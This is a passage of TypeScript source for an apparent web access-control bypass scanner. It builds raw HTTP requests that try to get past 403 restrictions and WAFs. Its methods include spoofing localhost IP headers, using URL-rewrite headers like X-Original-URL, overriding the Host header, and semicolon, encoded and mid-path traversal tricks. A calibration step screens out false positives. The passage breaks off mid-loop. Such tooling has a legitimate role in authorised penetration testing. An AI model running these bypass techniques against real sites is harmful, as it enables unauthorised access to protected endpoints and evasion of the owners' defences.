import * as net from 'net';
import * as tls from 'tls';

const corsHeaders = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'authorization, content-type',
};

const DEFAULT_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36';
const MAX_BODY_BYTES = 1_500_000;

type Confidence = 'high' | 'medium' | 'low';

interface BypassResult {
    technique: string;
    category: string;
    url: string;
    statusCode: number;
    contentLength: number;
    success: boolean;
    kind: 'bypass' | 'partial';
    evidence: string;
    headers?: Record<string, string>;
    responseTime: number;
    isWaf?: boolean;
    confidence: Confidence;
    title?: string;
    method?: string;
    httpVersion?: string;
    alsoVia?: string[];
    bodyHash?: string;
}

interface BaselineInfo {
    status: number;
    length: number;
    title: string;
    body: string;
    textTokens: Set<string>;
}

interface RawResponse {
    status: number;
    headers: Record<string, string>;
    body: string;
    location: string;
    time: number;
}

interface RawRequestOptions {
    method?: string;
    headers?: Record<string, string>;
    /** Extra header lines sent verbatim, used to test duplicate-header parsing. */
    rawHeaders?: Array<[string, string]>;
    body?: string;
    pathOverride?: string;
    timeoutMs?: number;
    httpVersion?: '1.0' | '1.1';
    omitHost?: boolean;
    chunked?: boolean;
    /** Send the request target in absolute form (GET http://host/path HTTP/1.1). */
    absoluteForm?: boolean;
    maxBodyBytes?: number;
}

// ──────────────────────────────────────────
// RAW HTTP CLIENT
// Native net/tls so we control the exact request line, HTTP version,
// Host header presence, path encoding, and header order. This is what
// makes un-normalized path and protocol tests meaningful.
// ──────────────────────────────────────────
function decodeChunked(buf: Buffer): Buffer | null {
    const out: Buffer[] = [];
    let pos = 0;

    while (true) {
        const lineEnd = buf.indexOf('\r\n', pos);
        if (lineEnd === -1) return null;

        const sizeLine = buf.subarray(pos, lineEnd).toString('latin1').split(';')[0].trim();
        const size = parseInt(sizeLine, 16);
        if (Number.isNaN(size)) return null;

        pos = lineEnd + 2;
        if (size === 0) return Buffer.concat(out);
        if (buf.length < pos + size + 2) return null;

        out.push(buf.subarray(pos, pos + size));
        pos += size + 2;
    }
}

function parseHttpResponse(buf: Buffer, startedAt: number): RawResponse | null {
    const headerEnd = buf.indexOf('\r\n\r\n');
    if (headerEnd === -1) return null;

    const head = buf.subarray(0, headerEnd).toString('latin1');
    const bodyBuf = buf.subarray(headerEnd + 4);
    const lines = head.split('\r\n');
    const statusMatch = lines[0]?.match(/^HTTP\/[\d.]+\s+(\d{3})/);
    if (!statusMatch) return null;

    const status = Number(statusMatch[1]);
    const headers: Record<string, string> = {};

    for (let i = 1; i < lines.length; i++) {
        const line = lines[i];
        const colon = line.indexOf(':');
        if (colon <= 0) continue;
        const key = line.slice(0, colon).trim().toLowerCase();
        const value = line.slice(colon + 1).trim();
        headers[key] = headers[key] ? `${headers[key]}, ${value}` : value;
    }

    let body = bodyBuf;
    const transferEncoding = (headers['transfer-encoding'] || '').toLowerCase();

    if (transferEncoding.includes('chunked')) {
        const decoded = decodeChunked(bodyBuf);
        if (decoded) body = decoded;
    } else if (headers['content-length'] !== undefined) {
        const length = parseInt(headers['content-length'], 10);
        if (!Number.isNaN(length) && length >= 0 && bodyBuf.length > length) {
            body = bodyBuf.subarray(0, length);
        }
    }

    return {
        status,
        headers,
        body: body.toString('utf8'),
        location: headers['location'] || '',
        time: Date.now() - startedAt,
    };
}

function rawHTTPRequest(urlStr: string, options: RawRequestOptions = {}): Promise<RawResponse | null> {
    return new Promise((resolve) => {
        let parsed: URL;
        try {
            parsed = new URL(urlStr);
        } catch {
            return resolve(null);
        }

        const isHttps = parsed.protocol === 'https:';
        const host = parsed.hostname.replace(/^\[|\]$/g, '');
        const port = parsed.port ? Number(parsed.port) : isHttps ? 443 : 80;
        const path = options.pathOverride !== undefined
            ? options.pathOverride
            : `${parsed.pathname}${parsed.search}`;

        const headers: Record<string, string> = {
            'User-Agent': DEFAULT_UA,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'identity',
            'Connection': 'close',
            ...(options.headers || {}),
        };

        const hasHeader = (name: string) =>
            Object.keys(headers).some(key => key.toLowerCase() === name.toLowerCase());

        if (options.omitHost) {
            for (const key of Object.keys(headers)) {
                if (key.toLowerCase() === 'host') delete headers[key];
            }
        } else if (!hasHeader('host')) {
            headers['Host'] = parsed.host;
        }

        if (options.body !== undefined && !options.chunked && !hasHeader('content-length')) {
            headers['Content-Length'] = String(Buffer.byteLength(options.body));
        }

        const headerBlock = [
            ...Object.entries(headers).map(([key, value]) => `${key}: ${value}`),
            ...(options.rawHeaders || [])
                .filter(([key]) => !(options.omitHost && key.toLowerCase() === 'host'))
                .map(([key, value]) => `${key}: ${value}`),
        ].join('\r\n');

        // Absolute-form request targets are accepted by many proxies and are
        // routed differently from origin-form, which is a known ACL bypass.
        const requestTarget = options.absoluteForm
            ? `${isHttps ? 'https' : 'http'}://${parsed.host}${path || '/'}`
            : (path || '/');

        const requestText =
            `${options.method || 'GET'} ${requestTarget} HTTP/${options.httpVersion || '1.1'}\r\n` +
            `${headerBlock}\r\n\r\n${options.body ?? ''}`;

        const startedAt = Date.now();
        const timeoutMs = options.timeoutMs ?? 5000;
        const maxBodyBytes = options.maxBodyBytes ?? MAX_BODY_BYTES;
        const chunks: Buffer[] = [];
        let total = 0;
        let settled = false;
        let socket: net.Socket;

        const done = (response: RawResponse | null) => {
            if (settled) return;
            settled = true;
            try { socket.destroy(); } catch { /* already closed */ }
            resolve(response);
        };

        try {
            socket = isHttps
                ? tls.connect({
                    host,
                    port,
                    servername: net.isIP(host) ? undefined : host,
                    rejectUnauthorized: false,
                    ALPNProtocols: ['http/1.1'],
                })
                : net.connect({ host, port });
        } catch {
            return resolve(null);
        }

        // On timeout keep whatever has already arrived instead of discarding a
        // complete response whose connection simply stayed open.
        socket.setTimeout(timeoutMs, () => done(parseHttpResponse(Buffer.concat(chunks), startedAt)));
        socket.on('error', () => done(null));

        const writeRequest = () => {
            try {
                socket.write(Buffer.from(requestText, 'utf8'));
            } catch {
                done(null);
            }
        };

        if (isHttps) socket.once('secureConnect', writeRequest);
        else socket.once('connect', writeRequest);

        socket.on('data', (chunk: Buffer) => {
            if (settled) return;

            chunks.push(chunk);
            total += chunk.length;

            if (total >= maxBodyBytes) {
                done(parseHttpResponse(Buffer.concat(chunks).subarray(0, maxBodyBytes), startedAt));
                return;
            }

            const buf = Buffer.concat(chunks);
            const headerEnd = buf.indexOf('\r\n\r\n');
            if (headerEnd === -1) return;

            const parsedResponse = parseHttpResponse(buf, startedAt);
            if (!parsedResponse) return;

            const bodyLength = buf.length - (headerEnd + 4);
            const transferEncoding = (parsedResponse.headers['transfer-encoding'] || '').toLowerCase();
            const contentLength = parsedResponse.headers['content-length'];

            if (transferEncoding.includes('chunked')) {
                if (decodeChunked(buf.subarray(headerEnd + 4)) !== null) done(parsedResponse);
            } else if (contentLength !== undefined) {
                const expected = parseInt(contentLength, 10);
                if (!Number.isNaN(expected) && bodyLength >= expected) done(parsedResponse);
            } else if (parsedResponse.status === 204 || parsedResponse.status === 304) {
                done(parsedResponse);
            }
        });

        const finish = () => {
            if (settled) return;
            done(parseHttpResponse(Buffer.concat(chunks), startedAt));
        };

        socket.on('end', finish);
        socket.on('close', finish);
    });
}

// ──────────────────────────────────────────
// BODY FINGERPRINTING & FALSE-POSITIVE ENGINE
// ──────────────────────────────────────────
function parseTitle(html: string): string {
    const match = html.match(/<title[^>]*>([^<]+)<\/title>/i);
    return match ? match[1].trim() : '';
}

function visibleText(html: string): string {
    return html
        .replace(/<script\b[\s\S]*?<\/script>/gi, ' ')
        .replace(/<style\b[\s\S]*?<\/style>/gi, ' ')
        .replace(/<!--[\s\S]*?-->/g, ' ')
        .replace(/<[^>]+>/g, ' ')
        .replace(/&nbsp;/gi, ' ')
        .replace(/&[a-z]+;/gi, ' ')
        .replace(/\s+/g, ' ')
        .trim();
}

function textTokens(text: string): Set<string> {
    const tokens = new Set<string>();
    const words = text.toLowerCase().match(/[a-z0-9_@.-]{3,}/g) || [];
    for (const word of words) tokens.add(word);
    return tokens;
}

function jaccard(a: Set<string>, b: Set<string>): number {
    if (a.size === 0 || b.size === 0) return 0;
    let intersection = 0;
    for (const item of a) if (b.has(item)) intersection++;
    return intersection / (a.size + b.size - intersection);
}

function bodySimilarity(body: string, reference: BaselineInfo): number {
    if (!body || !reference.body) return 0;

    const candidateTokens = textTokens(visibleText(body));
    const tokenScore = jaccard(candidateTokens, reference.textTokens);

    const lengthRatio = Math.min(body.length, reference.length) / Math.max(body.length, reference.length, 1);

    const titleA = parseTitle(body).toLowerCase();
    const titleB = reference.title.toLowerCase();
    const titleScore = titleA && titleB && titleA === titleB ? 1 : 0;

    return Math.round((tokenScore * 60) + (lengthRatio * 30) + (titleScore * 10));
}

function quickHash(text: string): string {
    const cleaned = text
        .replace(/[0-9a-f]{16,}/gi, '')
        .replace(/[A-Za-z0-9+/=]{24,}/g, '')
        .replace(/\b\d{8,}\b/g, '')
        .replace(/\s+/g, ' ')
        .slice(0, 8000);

    let hash = 5381;
    for (let i = 0; i < cleaned.length; i++) {
        hash = ((hash << 5) + hash) ^ cleaned.charCodeAt(i);
    }
    return (hash >>> 0).toString(36);
}

function makeBaseline(response: RawResponse): BaselineInfo {
    return {
        status: response.status,
        length: response.body.length,
        title: parseTitle(response.body),
        body: response.body,
        textTokens: textTokens(visibleText(response.body)),
    };
}

const WAF_FINGERPRINTS = [
    { name: 'Cloudflare', body: ['cloudflare', 'cf-ray', 'checking your browser', 'attention required'], header: ['cf-ray', 'cf-mitigated'] },
    { name: 'Akamai', body: ['akamai', 'access denied', 'reference #'], header: ['x-akamai-request-id'] },
    { name: 'Imperva', body: ['incapsula', 'imperva', 'incident id'], header: ['x-iinfo'] },
    { name: 'AWS WAF', body: ['awswaf', 'request blocked'], header: ['x-amzn-requestid', 'x-amzn-waf-action'] },
    { name: 'F5 BIG-IP', body: ['the requested url was rejected', 'request rejected'], header: ['x-wa-info'] },
    { name: 'ModSecurity', body: ['mod_security', 'not acceptable', 'security violation'], header: [] },
    { name: 'Wordfence', body: ['wordfence', 'a potentially unsafe operation'], header: [] },
    { name: 'Sucuri', body: ['sucuri', 'access denied - sucuri'], header: ['x-sucuri-id'] },
    { name: 'DDoS-Guard', body: ['ddos-guard', 'please wait while'], header: [] },
    { name: 'Barracuda', body: ['barracuda', 'web application firewall'], header: [] },
];

const WAF_STRONG_BODY = /(attention required|checking your browser|access denied|request blocked|request rejected|not acceptable|security violation|potentially unsafe operation|incident id|ddos-guard|please wait while|web application firewall)/i;

function detectWaf(body: string, headers: Record<string, string>, status: number): { isWaf: boolean; name: string } {
    const lowerBody = body.toLowerCase();
    const blockingStatus = [401, 403, 406, 429, 502, 503, 520, 521, 522, 523, 524].includes(status);
    const strongBody = WAF_STRONG_BODY.test(body);

    for (const waf of WAF_FINGERPRINTS) {
        const bodyMatch = waf.body.some(pattern => lowerBody.includes(pattern));
        // Never treat a normal 200 response as a WAF block just because the CDN
        // adds a header such as `cf-ray` or the page mentions "Cloudflare".
        const headerMatch = blockingStatus && waf.header.some(header => headers[header] !== undefined);
        if (headerMatch) return { isWaf: true, name: waf.name };
        if (bodyMatch && (blockingStatus || strongBody)) return { isWaf: true, name: waf.name };
    }

    if (blockingStatus &&
        (lowerBody.includes('blocked') ||
            lowerBody.includes('denied') ||
            lowerBody.includes('security') ||
            lowerBody.includes('captcha'))) {
        return { isWaf: true, name: 'Generic WAF' };
    }

    return { isWaf: false, name: '' };
}

const STRONG_ERROR_PATTERNS = [
    'page not found',
    '404 not found',
    'does not exist',
    'error 404',
    'bad request',
    'service unavailable',
    'under maintenance',
    'coming soon',
    'request blocked',
    'access denied',
    'you are not authorized',
    'permission denied',
    '403 forbidden',
];

const DEFAULT_PAGE_PATTERNS = [
    'it works!',
    'welcome to nginx',
    'apache2 default page',
    'test page for the apache',
    'iis windows server',
    'this is the default index page',
];

function looksLikeErrorPage(body: string, text: string): boolean {
    if (/type=["']password["']/i.test(body) && /(login|sign in|signin|username|password)/i.test(text)) {
        return true;
    }

    if (STRONG_ERROR_PATTERNS.some(pattern => text.includes(pattern))) {
        return body.length < 6000;
    }

    if (text.includes('not found') && body.length < 2500) return true;

    if ((text.includes('access denied') || text.includes('forbidden') || text.includes('unauthorized')) && body.length < 5000) {
        return true;
    }

    return false;
}

function looksLikeDefaultPage(text: string): boolean {
    return DEFAULT_PAGE_PATTERNS.some(pattern => text.includes(pattern));
}

function confidenceFor200(response: RawResponse, baseline: BaselineInfo, simTarget: number): Confidence {
    const title = parseTitle(response.body);
    const improvedFromDenied = baseline.status === 401 || baseline.status === 403;
    const clearlyDifferent = simTarget < 55;
    const titleChanged = title.length > 3 && title !== baseline.title;
    const lengthRatio = Math.min(response.body.length, baseline.length) / Math.max(response.body.length, baseline.length, 1);
    const sameShape = simTarget >= 75 && lengthRatio > 0.8;

    // A same-shape page is almost always the same resource rendered slightly
    // differently; never call that a high-confidence bypass.
    if (sameShape) return 'low';

    if (response.body.length > 1200 && titleChanged && clearlyDifferent) return 'high';
    if (response.body.length > 400 && (titleChanged || simTarget < 70)) return 'medium';
    // A denied endpoint answering 200 with different content is meaningful even
    // when the body is short (e.g. "Bypassed", JSON status, or a tiny stub).
    if (improvedFromDenied && clearlyDifferent && response.body.length >= 12) return 'medium';
    return 'low';
}

function looksLikeLoginPage(body: string): boolean {
    return /type=["']password["']/i.test(body) &&
        /(login|sign in|signin|username|password|authenticate)/i.test(visibleText(body));
}

/**
 * Reject a candidate when the *same technique* applied to a random path also
 * returns the same page. This is the ffuf-style calibration step and it is the
 * single biggest defence against catch-all/soft-404 false positives.
 */
function isCatchAll(candidate: RawResponse, control: RawResponse): boolean {
    if (candidate.status >= 500 || control.status >= 500) return false;
    if (Math.floor(candidate.status / 100) !== Math.floor(control.status / 100)) return false;

    const similarity = bodySimilarity(candidate.body, makeBaseline(control));
    if (similarity >= 85) return true;

    if (candidate.status >= 200 && candidate.status < 300 &&
        control.status >= 200 && control.status < 300) {
        const longest = Math.max(candidate.body.length, control.body.length, 1);
        const lengthClose = Math.abs(candidate.body.length - control.body.length) < Math.max(48, longest * 0.08);
        if (lengthClose && similarity >= 70) return true;
    }

    return false;
}

/**
 * Build the control request for a technique: same method/headers/request shape,
 * but the protected path replaced by a random path that does not exist.
 */
function buildControlTest(test: TestCase, targetPath: string, controlPath: string): TestCase {
    const transform = (value: string): string => {
        if (!value) return value;
        if (value === targetPath) return controlPath;
        if (value.includes(targetPath)) return value.split(targetPath).join(controlPath);
        return value;
    };

    let touchedPath = false;
    const headers: Record<string, string> = {};
    for (const [key, value] of Object.entries(test.headers || {})) {
        const next = transform(value);
        if (next !== value) touchedPath = true;
        headers[key] = next;
    }

    const rawHeaders = (test.rawHeaders || []).map(([key, value]) => {
        const next = transform(value);
        if (next !== value) touchedPath = true;
        return [key, next] as [string, string];
    });

    let pathOverride = test.pathOverride;
    if (pathOverride !== undefined) {
        if (pathOverride === '*') {
            pathOverride = controlPath;
        } else if (pathOverride.includes(targetPath)) {
            pathOverride = pathOverride.split(targetPath).join(controlPath);
            touchedPath = true;
        } else {
            pathOverride = controlPath;
        }
    }

    let url = test.url;
    if (!touchedPath) {
        try {
            url = `${new URL(test.url).origin}${controlPath}`;
        } catch {
            url = test.url;
        }
    }

    return { ...test, url, headers, rawHeaders, pathOverride };
}

// ──────────────────────────────────────────
// TEST CASE MODEL
// ──────────────────────────────────────────
interface TestCase {
    technique: string;
    category: string;
    url: string;
    pathOverride?: string;
    method: string;
    headers: Record<string, string>;
    rawHeaders?: Array<[string, string]>;
    httpVersion?: '1.0' | '1.1';
    omitHost?: boolean;
    chunked?: boolean;
    absoluteForm?: boolean;
    body?: string;
    priority: 1 | 2 | 3;
}

interface AddOptions {
    url?: string;
    pathOverride?: string;
    method?: string;
    headers?: Record<string, string>;
    rawHeaders?: Array<[string, string]>;
    httpVersion?: '1.0' | '1.1';
    omitHost?: boolean;
    chunked?: boolean;
    absoluteForm?: boolean;
    body?: string;
    priority?: 1 | 2 | 3;
}

function buildTestCases(origin: string, pathname: string, search: string, cleanPath: string): TestCase[] {
    const tests: TestCase[] = [];
    const seen = new Set<string>();

    // Strip a trailing slash for variant generation, but keep the real target
    // URL intact so the baseline path is not silently changed.
    const p = pathname.replace(/\/+$/, '');
    const baseTarget = `${origin}${pathname}${search}`;
    const query = search || '';
    const targetHost = new URL(origin).host;

    const withPath = (value: string): string => {
        let output = value.startsWith('/') ? value : `/${value}`;
        if (query && !output.includes('?')) {
            const hashIndex = output.indexOf('#');
            output = hashIndex === -1
                ? `${output}${query}`
                : `${output.slice(0, hashIndex)}${query}${output.slice(hashIndex)}`;
        }
        return output;
    };

    const add = (category: string, technique: string, options: AddOptions = {}) => {
        const method = (options.method || 'GET').toUpperCase();
        const headers = options.headers || {};
        const rawHeaders = options.rawHeaders || [];
        const url = options.url || baseTarget;
        const signature = [
            method,
            url,
            options.pathOverride || '',
            JSON.stringify(Object.keys(headers).sort().map(key => [key, headers[key]])),
            JSON.stringify(rawHeaders),
            options.httpVersion || '1.1',
            options.omitHost ? 'no-host' : 'host',
            options.chunked ? 'chunked' : '',
            options.absoluteForm ? 'absolute' : '',
        ].join('|');

        if (seen.has(signature)) return;
        seen.add(signature);

        tests.push({
            technique,
            category,
            url,
            method,
            headers,
            rawHeaders,
            pathOverride: options.pathOverride,
            httpVersion: options.httpVersion,
            omitHost: options.omitHost,
            chunked: options.chunked,
            absoluteForm: options.absoluteForm,
            body: options.body,
            priority: options.priority || 1,
        });
    };

    // ═══════════════════════════════════════════
    // 1. IP / PROXY HEADER SPOOFING
    // ═══════════════════════════════════════════
    const coreIpHeaders = [
        'X-Forwarded-For',
        'X-Real-IP',
        'X-Client-IP',
        'X-Remote-IP',
        'X-Originating-IP',
        'True-Client-IP',
        'Cluster-Client-IP',
        'CF-Connecting-IP',
        'X-ProxyUser-Ip',
        'Forwarded',
    ];
    const coreIps = ['127.0.0.1', '127.0.0.2', 'localhost', '0.0.0.0', '::1', '2130706433', '0x7f000001', '10.0.0.1'];

    for (const header of coreIpHeaders) {
        for (const ip of coreIps) {
            const value = header === 'Forwarded'
                ? `for=${ip};proto=https;host=localhost`
                : ip;
            add('IP Spoofing', `${header}: ${ip}`, {
                url: baseTarget,
                headers: { [header]: value },
                priority: ip === '127.0.0.1' ? 1 : 2,
            });
        }
    }

    const extendedIpHeaders = [
        'X-Forward-For',
        'X-Forwarded-For-Original',
        'X-Forwarded-By',
        'X-Forwarded-For-Ip',
        'X-Originally-Forwarded-For',
        'X-True-IP',
        'X-Real-Ip',
        'X-Custom-IP-Authorization',
        'X-Forwarded-Server',
        'Fastly-Client-IP',
        'X-Azure-ClientIP',
        'X-Azure-SocketIP',
        'X-Sucuri-ClientIP',
        'X-Envoy-External-Address',
        'Forwarded-For',
        'Forwarded-For-Ip',
        'Client-IP',
        'X-ProxyUser-IP',
        'X-Remote-Addr',
        'X-Original-Remote-Addr',
    ];
    for (const header of extendedIpHeaders) {
        add('IP Spoofing', `${header}: 127.0.0.1`, {
            url: baseTarget,
            headers: { [header]: '127.0.0.1' },
            priority: 2,
        });
    }

    const extendedIps = [
        '127.0.0.1:80',
        '127.0.0.1:443',
        '127.0.0.1:0',
        '127.1',
        '0177.0000.0000.0001',
        'http://127.0.0.1',
        'https://127.0.0.1',
        '[::1]',
        '[::1]:80',
        '[::1]:443',
        '0177.0.0.1',
        '0177.1',
        '0',
        '*',
        'null',
        'norealhost',
        '10.0.0.0',
        '192.168.0.1',
        '192.168.0.2',
        '192.168.1.0',
        '192.168.1.1',
        '172.16.0.1',
        '172.17.0.1',
        '8.8.8.8',
        '127.0.0.1, 127.0.0.1',
        '127.0.0.1, 8.8.8.8',
        '8.8.8.8, 127.0.0.1',
    ];
    for (const ip of extendedIps) {
        add('IP Spoofing', `X-Forwarded-For: ${ip}`, {
            url: baseTarget,
            headers: { 'X-Forwarded-For': ip },
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 2. URL OVERRIDE / REWRITE HEADERS
    // ═══════════════════════════════════════════
    const urlHeaders = [
        'X-Original-URL',
        'X-Original-URI',
        'X-Original-Path',
        'X-Rewrite-URL',
        'X-Forwarded-Prefix',
        'X-Forwarded-Path',
        'X-Forwarded-Uri',
        'X-Envoy-Original-Path',
        'X-HTTP-DestinationURL',
        'X-Request-Uri',
        'Request-Uri',
        'Uri',
        'Url',
        'Destination',
        'X-Forwarded',
        // Additional real-world routing headers used by byp4xx/nomore403.
        'Base-Url',
        'Http-Url',
        'Proxy-Url',
        'Redirect',
        'X-Proxy-Url',
        'X-Forward',
        'X-Referrer',
        'Referrer',
        'X-Arbitrary',
        'Profile',
        'X-WAP-Profile',
        'X-Original-Remote-Addr',
        'X-Forwarded-For-Original',
        'X-Originally-Forwarded-For',
        'X-True-IP',
        'CF-Connecting_IP',
        'Real-Ip',
    ];
    for (const header of urlHeaders) {
        add('URL Override', `${header}: ${cleanPath}`, {
            url: `${origin}/`,
            headers: { [header]: cleanPath },
            priority: 1,
        });
        add('URL Override', `${header}: ${cleanPath} (on target)`, {
            url: baseTarget,
            headers: { [header]: cleanPath },
            priority: 2,
        });
    }

    for (const value of [
        cleanPath,
        `//${cleanPath.replace(/^\//, '')}`,
        `/%2f${cleanPath.replace(/^\//, '')}`,
        `/%252f${cleanPath.replace(/^\//, '')}`,
        cleanPath.toUpperCase(),
    ]) {
        add('URL Override', `X-Original-URL: ${value}`, {
            url: `${origin}/`,
            headers: { 'X-Original-URL': value },
            priority: 2,
        });
    }

    add('URL Override', 'X-Original-URL + X-Forwarded-For', {
        url: `${origin}/`,
        headers: { 'X-Original-URL': cleanPath, 'X-Forwarded-For': '127.0.0.1' },
        priority: 1,
    });
    add('URL Override', 'X-Rewrite-URL + X-Forwarded-For', {
        url: `${origin}/`,
        headers: { 'X-Rewrite-URL': cleanPath, 'X-Forwarded-For': '127.0.0.1' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 3. HOST OVERRIDE
    // ═══════════════════════════════════════════
    const hostValues = [
        'localhost',
        '127.0.0.1',
        '127.0.0.1:80',
        '127.0.0.1:443',
        'localhost:80',
        'localhost:443',
        '[::1]',
        '[::1]:80',
        '0.0.0.0',
        '0',
        '*',
        'internal',
        'admin',
        targetHost,
    ];
    for (const hostValue of hostValues) {
        add('Host Override', `Host: ${hostValue}`, {
            url: baseTarget,
            headers: { Host: hostValue },
            priority: hostValue === 'localhost' || hostValue === '127.0.0.1' ? 1 : 2,
        });
    }

    for (const header of ['X-Forwarded-Host', 'X-Host', 'X-Forwarded-Server', 'X-HTTP-Host-Override']) {
        for (const hostValue of ['localhost', '127.0.0.1', '127.0.0.1:80']) {
            add('Host Override', `${header}: ${hostValue}`, {
                url: baseTarget,
                headers: { [header]: hostValue },
                priority: header === 'X-Forwarded-Host' && hostValue === 'localhost' ? 1 : 2,
            });
        }
    }

    add('Host Override', 'Host header removed', {
        url: baseTarget,
        omitHost: true,
        priority: 1,
    });
    add('Host Override', 'Forwarded: host=localhost', {
        url: baseTarget,
        headers: { Forwarded: 'for=127.0.0.1;proto=https;host=localhost' },
        priority: 1,
    });

    // ═══════════════════════════════════════════
    // 4. PATH MANIPULATION
    // ═══════════════════════════════════════════
    const segments = p.split('/').filter(Boolean);
    const file = segments.length > 0 ? segments[segments.length - 1] : '';
    const dir = p.slice(0, Math.max(0, p.length - file.length));

    const semicolonPaths = [
        `/.;${p}`,
        `/;${p}`,
        `/;/${p.replace(/^\//, '')}`,
        `/.;/${p.replace(/^\//, '')}`,
        `${p}/.;/`,
        `${p}/..;/`,
        `${p}/..;/..;/`,
        `${p};.css`,
        `${p};.js`,
        `${p};.html`,
        `${p};foo=bar`,
        `${p};jsessionid=none`,
        `${p};/`,
    ];
    for (const path of semicolonPaths) {
        add('Semicolon Injection', `Semicolon: ${path}`, {
            url: origin,
            pathOverride: withPath(path),
            priority: 1,
        });
    }

    const corePathVariants = [
        `${p}/`,
        `${p}//`,
        `${p}///`,
        `${p}/.`,
        `${p}/./`,
        `${p}/..`,
        `${p}/../`,
        `${p}/%2e/`,
        `${p}/%2e%2e/`,
        `${p}/%252e/`,
        `${p}/%252e%252e/`,
        `${p}/%ef%bc%8f`,
        `${p}/%ef%bc%8f..%ef%bc%8f`,
        `${p}..;/`,
        `${p};`,
        `${p};/`,
        `/${p.replace(/^\//, '')}/..;/`,
        `${p}%20`,
        `${p}%09`,
        `${p}%00`,
        `${p}%0a`,
        `${p}%0d`,
        `${p}%0d%0a`,
        `${p}%23`,
        `${p}%3f`,
        `${p}?`,
        `${p}#`,
        `${p}??`,
        `${p}?x=1`,
        `//${p.replace(/^\//, '')}`,
        `${p}//`,
        `/${p.replace(/^\//, '')}//`,
        `//;//${p.replace(/^\//, '')}`,
        `${dir}..%2f${file}`,
        `${dir}..%252f${file}`,
        `${dir}../${file}`,
        `${dir}./${file}`,
        `/.%2e${p}`,
        `/%2e${p}`,
        `/%2e%2e${p}`,
        `/%252e${p}`,
        `/%252e%252e${p}`,
        `${p}.json`,
        `${p}.html`,
        `${p}.css`,
        `${p}.js`,
        `${p}.xml`,
        `${p}.txt`,
        `${p}.php`,
        `${p}.asp`,
        `${p}.aspx`,
        `${p}.jsp`,
        `${p}/index`,
        `${p}/index.html`,
        `${p}/index.php`,
        `${p}/default.aspx`,
        `${p}~`,
        `${p}*`,
        `${p}::$DATA`,
    ];
    for (const path of [...new Set(corePathVariants)]) {
        add('Path Manipulation', `Path: ${path}`, {
            url: origin,
            pathOverride: withPath(path),
            priority: 1,
        });
    }

    const encodedPathVariants = [
        p.replace(/\//g, '%2f'),
        p.replace(/\//g, '%252f'),
        p.replace(/\//g, '%EF%BC%8F'),
        p.replace(/\//g, '%ef%bc%8f'),
        p.replace(/\//g, '%c0%af'),
        p.replace(/\//g, '%e0%80%af'),
        p.replace(/\//g, '%u002f'),
        p.replace(/\//g, '\\'),
        p.replace(/\//g, '%5c'),
        `${p}%2e`,
        `${p}%2e/`,
        `${p}..\\`,
        `${p}..%5c`,
        `${p}.`,
        `${p}..`,
        `${p}...`,
        `${dir}%c0%ae%c0%ae/${file}`,
        `/./${p.replace(/^\//, '')}`,
        `/../${p.replace(/^\//, '')}`,
        `/${p.replace(/^\//, '')}/.`,
        `/${p.replace(/^\//, '')}/..`,
        `/${p.replace(/^\//, '')}/%2e%2e`,
        `/${p.replace(/^\//, '')}//.`,
        `/${p.replace(/^\//, '')}//..`,
    ];
    for (const path of [...new Set(encodedPathVariants)]) {
        add('Deep Encoding', `Encoded: ${path}`, {
            url: origin,
            pathOverride: withPath(path),
            priority: 2,
        });
    }

    const caseVariants = [
        `/${p.replace(/^\//, '').split('/').map(part => part.charAt(0).toUpperCase() + part.slice(1)).join('/')}`,
        `/${p.replace(/^\//, '').toUpperCase()}`,
        `/${p.replace(/^\//, '').toLowerCase()}`,
    ];
    for (const path of caseVariants) {
        add('Path Manipulation', `Case: ${path}`, {
            url: origin,
            pathOverride: withPath(path),
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 4b. MID-PATH INJECTION (byp4xx / nomore403 methodology)
    // ═══════════════════════════════════════════
    // Insert a normalization-confusing segment between the parent directory
    // and the protected segment: /admin -> /..;/admin, /%2e/admin, /;//admin.
    // This is the class of bug that actually bypasses proxy ACLs in the wild.
    const midPathTokens: Array<[string, 1 | 2]> = [
        ['..;', 1], ['.;', 1], [';', 1], ['%2e', 1], ['%2e%2e', 1],
        ['%ef%bc%8f', 1], ['//', 1], ['..;/..;', 1], ['..%2f', 1], ['.%2e', 1],
        ['..;%2f', 2], ['..%2f..%2f', 2], ['..%5c', 2], ['..%00', 2], ['..%ff', 2],
        ['%252f', 2], ['%c0%af', 2], ['%e0%80%af', 2], ['%5c', 2], ['%5c..%5c', 2],
        ['\\..\\', 2], ['..\\', 2], [';foo=bar', 2], [';%2f..', 2], [';%2f..%2f', 2],
        [';/..', 2], [';/../..', 2], [';/.%2e', 2], ['.randomstring', 2], ['*', 2],
        ['?', 2], ['??', 2], ['#', 2], ['%23', 2], ['%3f', 2], ['%20', 2],
        ['%09', 2], ['%0d', 2], ['%0a', 2], ['%00', 2], ['.', 2], ['..', 2],
        ['///', 2], [';%09', 2], [';x', 2],
    ];
    for (const [token, priority] of midPathTokens) {
        add('Mid-path Injection', `Mid-path: /${token}/${file}`, {
            url: origin,
            pathOverride: withPath(`${dir}${token}/${file}`),
            priority,
        });
    }

    // ═══════════════════════════════════════════
    // 4c. END-PATH MANIPULATION
    // ═══════════════════════════════════════════
    const endPathTokens: string[] = [
        '/.', '/..', '/...', '/', '//', '///', '/;', '/;/', '/.;', '/.;/', '/..;/',
        '/..;', '/%2e', '/%2e%2e', '/%2f', '/%5c', '/%ef%bc%8f', '/..%2f', '/..%5c',
        '/%00', '/%ff', '/.randomstring', '~', '*', '::$DATA', '%20', '%09', '%00',
        '%0d', '%0a', '?', '??', '#', '%23', '%3f', '.json', '.html', '.php',
        '.asp', '.aspx', '.jsp', '.xml', '.txt', '.bak', '.old', '.swp',
    ];
    for (const token of [...new Set(endPathTokens)]) {
        add('Path Manipulation', `End-path: ${p}${token}`, {
            url: origin,
            pathOverride: withPath(`${p}${token}`),
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 4d. SINGLE-CHARACTER CASE FLIPPING
    // ═══════════════════════════════════════════
    // Flipping one character at a time is more surgical than upper/lower-casing
    // the whole segment and defeats naive case-sensitive ACL string compares.
    if (file.length <= 32) {
        for (let i = 0; i < file.length; i++) {
